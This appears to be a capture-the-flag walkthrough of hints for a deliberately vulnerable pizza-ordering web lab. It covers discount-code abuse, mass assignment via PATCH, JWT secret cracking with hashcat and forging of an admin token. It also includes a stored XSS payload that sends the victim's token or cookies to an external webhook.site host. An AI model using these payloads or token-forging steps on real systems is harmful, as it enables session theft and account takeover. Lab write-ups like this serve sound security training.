* Hint : **Can apply the discount multiple times?**

  * Given discount code `PIZZA-10`
  * Place a order with discount code `/api/orders`;
```text
"discount":["PIZZA-10","PIZZA-10"]
```


* Hint : **My favourite bug is mass assignment.**

  * Place an order, look at `GET https://[link]/api/orders/1`
  * Change it to `PATCH https://[link]/api/orders/2`
  * And add ```Content-Type : application/json```
  * Place another order and send the changes immediately;


* Hint : **Ask support.**

  * In Support
    ```text
    <img src=x onerror="this.src='https://webhook.site/<link>/?s='+btoa(localStorage.token||document.cookie||'none')">
    ```
  * In webhook you will get string encoded in base64
  * Use base64 to get token
  * Paste in local storage token and refresh
  * In `/api/admin/flag` 


* Hint : **JWT**  Lab variant: `cheesy-007`

  * copy the token after login
  * Use Hashcat ; `hashcat -a 0 -m 16500 'TOKEN_VALUE' /home/rockyou.txt`
  * Use JWT debugger and change to `"id": 1, "username": "admin", "role": "admin"`
  * paste the output in token and refresh and flag found in `/api/admin/stats` : `x-flag:`
 
 
* Hint : **Reorder some food.**  Lab variant: `cheesy-010`

  * Given 20% off your first order with code `FOUNDERS20`
  * Place a order with discount code
  * Go back and reorder
  * Set `Content-Type` : `application/json` and ` {"coupon_code":"FOUNDERS20"} ` and get flag

